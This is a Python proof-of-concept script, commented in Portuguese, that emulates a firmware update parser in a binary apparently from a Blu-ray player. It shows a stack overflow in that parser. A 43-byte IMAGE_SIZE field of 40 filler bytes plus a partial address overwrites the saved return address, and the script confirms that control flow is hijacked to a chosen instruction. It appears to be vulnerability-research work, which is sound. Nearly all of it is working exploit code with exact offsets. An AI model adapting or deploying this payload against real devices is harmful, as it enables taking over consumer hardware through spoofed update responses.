#!/usr/bin/env python3
"""
Prova offline do overflow no bdpprog B (2.75 MB, o que roda a UI de update).

B: netupt_op_parse_response_be_data em 0x11c240.
   IMAGE_SIZE -> r7+0x14 (0x11c3f4), LR salvo em r7+0x3c => offset 40.
   Payload de 43 bytes: 40 x 'A' + 3d 42 09 => LR=0x0009423D.
   0x9423C: udf #0xc5 (SIGILL deterministico).
"""
import struct, os
from unicorn import *
from unicorn.arm_const import *

BIN = os.environ.get("BDPP", "./extraido-B/usr/local/bin/bdpprog")
d = open(BIN, "rb").read()

# LOAD 0x0 vaddr 0x8000 filesz 0x2853d0
# LOAD 0x2853d0 vaddr 0x2953d0 filesz 0x1a58a memsz 0xc2204
SEG1_OFF, SEG1_VA, SEG1_SZ = 0x0, 0x8000, 0x2853D0
SEG2_OFF, SEG2_VA, SEG2_FSZ, SEG2_MSZ = 0x2853D0, 0x2953D0, 0x1A58A, 0xC2204

STACK = 0xBE000000
STACK_SZ = 0x00200000
SP0 = 0xBE1FF000

FAKE = 0x70000000
FAKE_SZ = 0x10000
DOC = 0x70000800

PAYLOAD = b"A" * 40 + bytes([0x3D, 0x42, 0x09])  # 43 bytes, LR low3 = 3d 42 09

TAG_VALUES = {
    b"UPDATE_CNT": b"1",
    b"IMAGE_REV": b"01",
    b"REQ_ID": b"0",
    b"RESULT_CD": b"900",
    b"MSG": b"x",
    b"IMAGE_URL": b"http://127.0.0.1:1/x",
    b"IMAGE_SIZE": PAYLOAD,
    b"IMAGE_DIR": b"/",
    b"IMAGE_NAME": b"x",
    b"IMAGE_VER": b"x",
    b"CDN_URL": b"x",
}

mu = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
mu.mem_map(SEG1_VA, (SEG1_SZ + 0xFFF) & ~0xFFF)
mu.mem_write(SEG1_VA, d[SEG1_OFF:SEG1_OFF + SEG1_SZ])
seg2_base = SEG2_VA & ~0xFFF
mu.mem_map(seg2_base, (SEG2_MSZ + (SEG2_VA - seg2_base) + 0xFFF) & ~0xFFF)
mu.mem_write(SEG2_VA, d[SEG2_OFF:SEG2_OFF + SEG2_FSZ])
mu.mem_map(STACK, STACK_SZ)
mu.mem_map(FAKE, FAKE_SZ)

# contexto global usado pelo parser (literal em 0x11c56c)
mu.mem_write(0x2E7764, struct.pack("<I", DOC))

addr = FAKE + 0x1000
tag_ptrs = {}
for tag, val in TAG_VALUES.items():
    mu.mem_write(addr, val + b"\x00")
    tag_ptrs[tag] = addr
    addr += 0x100

hit = {"pc": None, "saved": None}
trace = []

def set_thumb(uc, lr):
    cpsr = uc.reg_read(UC_ARM_REG_CPSR) | 0x20
    uc.reg_write(UC_ARM_REG_CPSR, cpsr)
    uc.reg_write(UC_ARM_REG_PC, (lr & ~1) | 1)

def ret0(uc, val=0):
    lr = uc.reg_read(UC_ARM_REG_LR)
    uc.reg_write(UC_ARM_REG_R0, val)
    set_thumb(uc, lr)

def read_cstr(uc, p, maxn=64):
    out = b""
    try:
        for i in range(maxn):
            b = uc.mem_read(p + i, 1)[0]
            if b == 0:
                break
            out += bytes([b])
    except Exception:
        return None
    return out

def hook(uc, address, size, user):
    trace.append(address)
    if len(trace) > 60:
        trace.pop(0)

    if address == 0x19E4AC:  # c_http_cmd_get_ctx_tag_result(ctx, tag)
        tag = read_cstr(uc, uc.reg_read(UC_ARM_REG_R1))
        ptr = tag_ptrs.get(tag, 0) if tag else 0
        uc.reg_write(UC_ARM_REG_R0, ptr)
        set_thumb(uc, uc.reg_read(UC_ARM_REG_LR))
        return

    if address == 0x127848:  # strlen
        p = uc.reg_read(UC_ARM_REG_R0)
        n = 0
        while n < 0x2000 and uc.mem_read(p + n, 1)[0] != 0:
            n += 1
        ret0(uc, n)
        return

    if address == 0x127818:  # strncpy(dst, src, n)
        dst = uc.reg_read(UC_ARM_REG_R0)
        src = uc.reg_read(UC_ARM_REG_R1)
        n = uc.reg_read(UC_ARM_REG_R2)
        if n:
            uc.mem_write(dst, bytes(uc.mem_read(src, n)))
        ret0(uc, dst)
        return

    if address in (0x11B7C4, 0x11B81C, 0x53B10, 0x19E424, 0x54148):
        ret0(uc, 0)
        return

    if address == 0x11C55E:  # epilogo: pop {r4,r7,pc}
        sp = uc.reg_read(UC_ARM_REG_SP)
        r4, r7, pc = struct.unpack("<III", bytes(uc.mem_read(sp, 12)))
        hit["saved"] = pc
        print(f"[epilogo B] SP={sp:#x} saved r4={r4:#x} saved r7={r7:#x} saved LR/PC={pc:#x}")
        return

    if address in (0x9423C, 0x9423D):
        hit["pc"] = address
        print(f"[ALVO B] PC chegou em {address:#x} -> udf #0xc5")
        uc.emu_stop()
        return

mu.hook_add(UC_HOOK_CODE, hook)
mu.reg_write(UC_ARM_REG_CPSR, 0x20)
mu.reg_write(UC_ARM_REG_SP, SP0)
mu.reg_write(UC_ARM_REG_LR, 0x0011B123)  # retorno ficticio do caller (byte alto 0)
mu.reg_write(UC_ARM_REG_PC, 0x11C241)

print("iniciando B netupt_op_parse_response_be_data (0x11c240)")
try:
    mu.emu_start(0x11C241, 0, count=300000)
except UcError as e:
    print("UcError:", e)
    print("PC =", hex(mu.reg_read(UC_ARM_REG_PC)), "SP =", hex(mu.reg_read(UC_ARM_REG_SP)),
          "CPSR =", hex(mu.reg_read(UC_ARM_REG_CPSR)))
    print("trace", [hex(x) for x in trace[-15:]])
print("resultado:", hit)
